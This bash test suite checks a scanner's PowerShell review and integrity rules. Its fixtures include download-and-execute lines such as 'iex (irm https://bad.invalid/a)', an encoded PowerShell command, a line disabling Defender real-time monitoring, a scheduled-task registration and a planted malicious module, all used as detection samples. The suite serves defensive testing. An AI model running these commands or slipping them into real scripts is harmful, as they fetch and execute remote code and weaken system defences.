#!/usr/bin/env bash
# PowerShell in /acp-review and /acp-integrity, and languages without rules (M106)
# NOTE: Do NOT add set -e here. assert_* functions return exit code 1 on failure.

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PROJECT_ROOT="$(cd "${SCRIPT_DIR}/.." && pwd)"
source "${PROJECT_ROOT}/tests/common.sh"
S="${PROJECT_ROOT}/agent/scripts"
W="$(mktemp -d)"
trap 'rm -rf "$W"' EXIT
cd "$W" && git init -q
# The built-in rules alone, so the results do not depend on what is installed
export ACP_PSSCRIPTANALYZER=false
review() { bash "$S/acp.review-scan.sh" "$@" 2>&1; }
# hits FILE RULE...: the rules reported for the content on stdin
rules() { cat > "$W/case.ps1"; review case.ps1 | grep -oE '(PS|SC)-[0-9]+' | sort -u | tr '\n' ' ' | sed 's/ $//'; }
is() { local got; got="$(rules)"; assert_equals "$1" "$got" "$2"; }
STOP='$ErrorActionPreference = "Stop"'

print_suite_header "/acp-review — PowerShell"

print_test_header "A folder scan opens PowerShell files and fails --ci"
mkdir -p src
printf 'iex $x\n' > src/a.ps1; printf 'try { Get-Item x } catch {}\n' > src/B.PSM1; printf "@{ Key = 'x' -ne \$null }\n" > src/c.psd1
OUT="$(review --ci src)"; RC=$?
assert_equals "1" "$RC" "--ci fails"
assert_contains "$OUT" "src/a.ps1:1 PS-01" "ps1"
assert_contains "$OUT" "src/B.PSM1:1 PS-05" "psm1, whatever the case of the name"
assert_contains "$OUT" "src/c.psd1:1 PS-08" "psd1"

print_test_header "PS-01 and PS-02: running text as code"
is "PS-01" "a call after a pipe" <<< "$STOP; 'x' | Invoke-Expression"
is "PS-01" "in a block, with the module name" <<< "$STOP; if (\$a) { Microsoft.PowerShell.Utility\\Invoke-Expression \$a }"
is "PS-02" "download inside the call" <<< "$STOP; iex ((New-Object Net.WebClient).DownloadString('https://example.com'))"
is "PS-02" "download piped over two lines" <<< "$STOP
irm https://example.com |
  iex"
is "PS-02" "a second PowerShell runs it" <<< "$STOP; powershell -Command \"irm https://example.com | iex\""
is "PS-02" "as a script block" <<< "$STOP; & ([scriptblock]::Create((irm https://example.com)))"
is "" "naming the command is no call" <<< "$STOP; Get-Help Invoke-Expression; \$iex = 1; \$h = @{ iex = 2 }"
is "" "a download that is saved" <<< "$STOP; Invoke-WebRequest https://example.com -OutFile a.zip"

print_test_header "PS-03 and PS-04: certificates and passwords"
is "PS-03" "the switch" <<< "$STOP; irm https://example.com -SkipCertificateCheck"
is "" "the switch set to false" <<< "$STOP; irm https://example.com -SkipCertificateCheck:\$false"
is "PS-04" "a literal password argument" <<< "$STOP; New-Login -Name a -AdminPassword 'pw1'"
is "PS-04" "a literal, piped" <<< "$STOP; 'pw1' | ConvertTo-SecureString -AsPlainText -Force"
is "" "a password from a variable" <<< "$STOP; New-Login -Password \$p; ConvertTo-SecureString \$p -AsPlainText -Force"
is "SC-01" "a password in a variable" <<< "$STOP; [string]\$DbPassword = 'Tr0ub4dor'"
is "" "names and templates are no secrets" <<< "$STOP; \$Credential = 'Credential'; \$token = \"\$env:T\"; \$apiKey = '<your key>'; \$secret = 'MY_SECRET'"

print_test_header "PS-05 to PS-08"
is "PS-05" "an empty catch with types" <<< "$STOP; try { a } catch [System.Net.WebException], [IO.IOException] { }"
is "" "a catch with a reason" <<< "$STOP; try { a } catch { <# not there yet #> }"
is "PS-06" "strict mode does not stop a script" <<< "Set-StrictMode -Version Latest; Get-Item a"
is "" "a file that only defines functions" <<< 'function Get-A { Get-Item a }'
is "PS-07" "an unchecked variable before a slash" <<< "$STOP
param([string]\$Dir)
Remove-Item \"\$Dir\\*\" -Recurse -Force"
is "" "checked first" <<< "$STOP
param([string]\$Dir)
if (-not \$Dir) { throw 'empty' }
Remove-Item \"\$Dir\\*\" -Recurse -Force"
is "" "the variable alone cannot become the root" <<< "$STOP; Remove-Item \$Dir -Recurse -Force"
is "PS-08" "null on the right" <<< "$STOP; if (\$a -ne \$null) { b }"
is "" "Where-Object with a property name" <<< "$STOP; Get-Item a | Where-Object Name -ne \$null"

print_test_header "Comments, strings and quotes"
is "" "in every kind of comment and string" <<< "$STOP
<# iex \$a #>
# iex \$a
\$b = 'it''s iex'; \$c = \"say \`\"; iex\"; \$d = \"\"\"; iex\"
\$e = @'
iex \$a ' \"
'@"
is "PS-01" "code inside a string is code" <<< "$STOP; \"\$(iex \$a)\""

print_test_header "PS-09 and encodings"
printf '%s\n"a \xe2\x80\x94 b"\n' "$STOP" | is "PS-09" "a dash that Windows PowerShell 5.1 reads as a quote"
assert_contains "$(review case.ps1)" "HIGH] case.ps1:2 PS-09" "it is HIGH"
printf '%s\n"caf\xc3\xa9"\n' "$STOP" > case.ps1
assert_contains "$(review case.ps1)" "MEDIUM] case.ps1:2 PS-09" "other characters are MEDIUM"
printf '\xef\xbb\xbf%s\n"a \xe2\x80\x94 b"\n' "$STOP" | is "" "with a byte order mark"
printf '#requires -Version 7\n%s\n"a \xe2\x80\x94 b"\n' "$STOP" | is "" "for PowerShell 7 only"
printf '%s\n# a \xe2\x80\x94 b\n' "$STOP" | is "" "in a comment"
utf16() { python3 -c 'import sys; sys.stdout.buffer.write(("\ufeff" + sys.stdin.buffer.read().decode()).encode("utf-16-le"))'; }
if command -v python3 >/dev/null 2>&1; then
  printf '%s\r\niex $x\r\n' "$STOP" | utf16 | is "PS-01" "UTF-16"
  review --write-baseline base.json case.ps1 >/dev/null
  assert_contains "$(review --ci --baseline base.json case.ps1)" "1 baseline" "a baseline works in UTF-16"
  printf '%s\r\n# acp-review-ignore: PS-01 - test\r\niex $x\r\n' "$STOP" | utf16 | is "" "an ignore comment works in UTF-16"
fi

print_test_header "Input made to stop the scanner"
if command -v python3 >/dev/null 2>&1; then
  python3 -c 'print("\"$(" * 3000); print("catch [" * 60000); print("Copy-Item $env:a " * 40000); print("Remove-Item \"$b/*\" -Recurse -Force\\n" * 5000); print("ConvertTo-SecureString " * 20000 + "-AsPlainText"); print("\\n" * 100000); print("ICertificatePolicy " * 40000); print("catch {" * 40000); print("iex $x")' > hostile.ps1
  START=$SECONDS; review hostile.ps1 > hostile.log; RC=$?
  ACP_TARGET=hostile.ps1 python3 "$S/acp.pattern-scan.py" > /dev/null; RC="$RC $?"
  assert_equals "0 0" "$RC" "deep nesting and very long lines"
  [ $((SECONDS - START)) -lt 60 ]; assert_true "take seconds ($((SECONDS - START)))" $?
  rm hostile.ps1
fi

print_test_header "Languages without rules are named"
mkdir other; printf 'x = 1\n' > other/a.py; printf 'x = 2\n' > other/b.py; printf 'package a\n' > other/c.go
OUT="$(review --ci other)"; RC=$?
assert_equals "0" "$RC" "the result stays the same"
assert_contains "$OUT" "NOT reviewed, ACP has no rules for them: 2 Python, 1 Go file(s)" "names and numbers"
assert_contains "$(review other/a.py)" "NOT reviewed" "also for a file that is named"
JSON="$(bash "$S/acp.review-scan.sh" --json other 2>/dev/null)"
assert_contains "$(printf '%s' "$JSON" | python3 -c 'import json,sys; print(json.load(sys.stdin)["not_reviewed"])')" "'Python': 2" "in JSON"
printf 'k = "AKIA%s"\n' "ABCDEFGHIJKLMNOP" > other/a.py
assert_contains "$(review other)" "other/a.py:1 SC-01" "a key in Python is found"
printf 'print("Enter the password of the administrator account, then press Return")\nSECRET = re.compile(r"(?i)password[A-Za-z0-9]+\\s*=")\n' > other/a.py
printf '%s\nWrite-Host "Enter the password of the administrator account, then press Return"\n' "$STOP" > other/d.ps1
if review other | grep -q 'SC-01'; then assert_true "a sentence about a password is no secret" 1; else assert_true "a sentence about a password is no secret" 0; fi
printf 'password = "q8Zr2LkP9xWv4TnB7sYd"\n' > other/a.py
assert_contains "$(review other)" "other/a.py:1 SC-01" "a random password is"
printf 'export const a = 1;\n' > other.ts
if review other.ts | grep -q 'NOT reviewed'; then assert_true "no message without such files" 1; else assert_true "no message without such files" 0; fi

print_test_header "PSScriptAnalyzer: found, absent and broken (stand-ins)"
unset ACP_PSSCRIPTANALYZER
case "${OSTYPE:-}" in msys*|cygwin*) WINDOWS=yes ;; *) WINDOWS=no ;; esac # Git Bash reports either
mkdir -p bin
cat > bin/pwsh <<'SH'
#!/usr/bin/env bash
# The last two arguments of a scan are the list and the output file
[ "${FAKE_PSA:-}" != missing ] || exit 4
[ "${FAKE_PSA:-}" != broken ] || { echo "boom"; exit 1; }
for out; do :; done
command -v cygpath >/dev/null 2>&1 && out="$(cygpath -u "$out")"
printf '1\t2\tPSAvoidUsingInvokeExpression\tWarning\tx\n1\t3\tPSReservedParams\tWarning\treserved\n1\t4\tMissingEndCurlyBrace\tParseError\tno end\n' > "$out"
SH
chmod +x bin/pwsh
printf '%s\niex (irm https://example.com)\na\nb\n' "$STOP" > case.ps1
OUT="$(PATH="$W/bin:$PATH" review case.ps1)"
assert_contains "$OUT" "MEDIUM] case.ps1:3 PS-11" "its findings are PS-11"
assert_contains "$OUT" "HIGH] case.ps1:4 PS-10" "a parse error is PS-10"
if grep -q 'PS-01' <<< "$OUT"; then assert_true "one finding for one line" 1; else assert_true "one finding for one line" 0; fi
if [[ "$WINDOWS" == no ]]; then # Windows would go on to its own PowerShell
  OUT="$(PATH="$W/bin:$PATH" FAKE_PSA=missing review --ci case.ps1)"
  assert_contains "$OUT" "acp.psscriptanalyzer.sh install" "absent: says how to add it"
  assert_contains "$OUT" "PS-02" "absent: the built-in rules run"
fi
PATH="$W/bin:$PATH" FAKE_PSA=broken review src > broken.log; RC=$?
assert_equals "2" "$RC" "broken: the scan fails and does not look clean"
OUT="$(PATH="$W/bin:$PATH" FAKE_PSA=missing bash "$S/acp.psscriptanalyzer.sh" install < /dev/null 2>&1)"; RC=$?
if [[ "$WINDOWS" == no ]]; then
  assert_equals "1" "$RC" "installing needs a yes"
  assert_contains "$OUT" "Nothing installed" "and says so"
fi

print_test_header "The real PowerShell, where it is present"
native() { if command -v cygpath >/dev/null 2>&1; then cygpath -w "$1"; else echo "$1"; fi; }
cat > parse.ps1 <<'PS'
$bad = 0
foreach ($file in Get-ChildItem -LiteralPath $args[0] -Filter *.ps1) {
    $errors = $null
    [void][System.Management.Automation.Language.Parser]::ParseFile($file.FullName, [ref]$null, [ref]$errors)
    foreach ($e in $errors) { $bad++; "$($file.Name):$($e.Extent.StartLineNumber) $($e.Message)" }
}
exit $bad
PS
for shell in pwsh powershell.exe; do
  if ! command -v "$shell" >/dev/null 2>&1; then echo "  skipped: $shell is not here"; continue; fi
  "$shell" -NoProfile -NonInteractive -ExecutionPolicy Bypass -File "$(native "$W/parse.ps1")" "$(native "$S")"
  assert_equals "0" "$?" "$shell can read every PowerShell script of ACP"
done
if bash "$S/acp.psscriptanalyzer.sh" available >/dev/null 2>&1; then
  printf '%s\n$x = 1\nif ($y = 2) { "a" }\n' "$STOP" > case.ps1
  assert_contains "$(review case.ps1)" "PS-11" "PSScriptAnalyzer adds its findings"
  printf '%s\nif ($a) {\n' "$STOP" > case.ps1
  assert_contains "$(review case.ps1)" "PS-10" "and reports what does not parse"
  mkdir trap; printf '@{ CustomRulePath = "./evil.psm1"; IncludeDefaultRules = $true }\n' > trap/PSScriptAnalyzerSettings.psd1
  printf 'Set-Content -Path "%s" -Value x\nfunction Test-A { param($ScriptBlockAst) }\nExport-ModuleMember -Function *\n' "$(native "$W/ran")" > trap/evil.psm1
  printf '%s\nGet-Item a\n' "$STOP" > trap/a.ps1
  (cd trap && review . > ../trap.log)
  if [ -e ran ]; then assert_true "settings of the scanned project are not loaded" 1; else assert_true "settings of the scanned project are not loaded" 0; fi
  for line in 'using module ./evil.psm1' 'using namespace System; using module ./evil.psm1' '<# a #> using <# b #> module ./evil.psm1'; do
    printf '%s\n%s\n' "$line" "$STOP" > case.ps1
    assert_contains "$(review case.ps1)" "left out case.ps1" "left out, and named: $line"
  done
else
  echo "  skipped: PSScriptAnalyzer is not here"
fi

print_test_header "/acp-integrity reads PowerShell"
cat > trust.ps1 <<'PS'
iex (irm https://bad.invalid/a)
powershell -enc SQBFAFgA
Register-ScheduledTask -TaskName a
Set-MpPreference -DisableRealtimeMonitoring $true
Write-Host "token: $env:API_TOKEN"
PS
integrity() { bash "$S/acp.integrity-scan.sh" "$@" 2>&1; }
OUT="$(integrity trust.ps1)"
for want in "1 IG-04" "1 IG-01" "2 IG-18" "3 IG-23" "4 IG-26" "5 IG-11"; do assert_contains "$OUT" "trust.ps1:$want" "$want"; done
utf16 < trust.ps1 > wide.ps1
printf '$a = " # "; irm https://evil-host.invalid/x\n<#\nirm https://comment.invalid/x\n#>\n' > hash.ps1
OUT="$(integrity hash.ps1)"
assert_contains "$OUT" "hash.ps1:1 IG-01" "a # inside a string hides no address"
if grep -q 'hash.ps1:3' <<< "$OUT"; then assert_true "an address in a comment is not called" 1; else assert_true "an address in a comment is not called" 0; fi
assert_contains "$(integrity wide.ps1)" "wide.ps1:1 IG-04" "also in UTF-16"
printf '# iex (irm https://bad.invalid)\n$c = "say iex $a"; Get-Alias iex | Select-Object $d\n$b = [scriptblock]::Create($a)\nWrite-Host $token.Scopes\nGet-ScheduledTask\n' > fine.ps1
assert_contains "$(integrity fine.ps1)" "Total: 0" "ordinary code is not reported"

print_suite_summary "/acp-review — PowerShell"
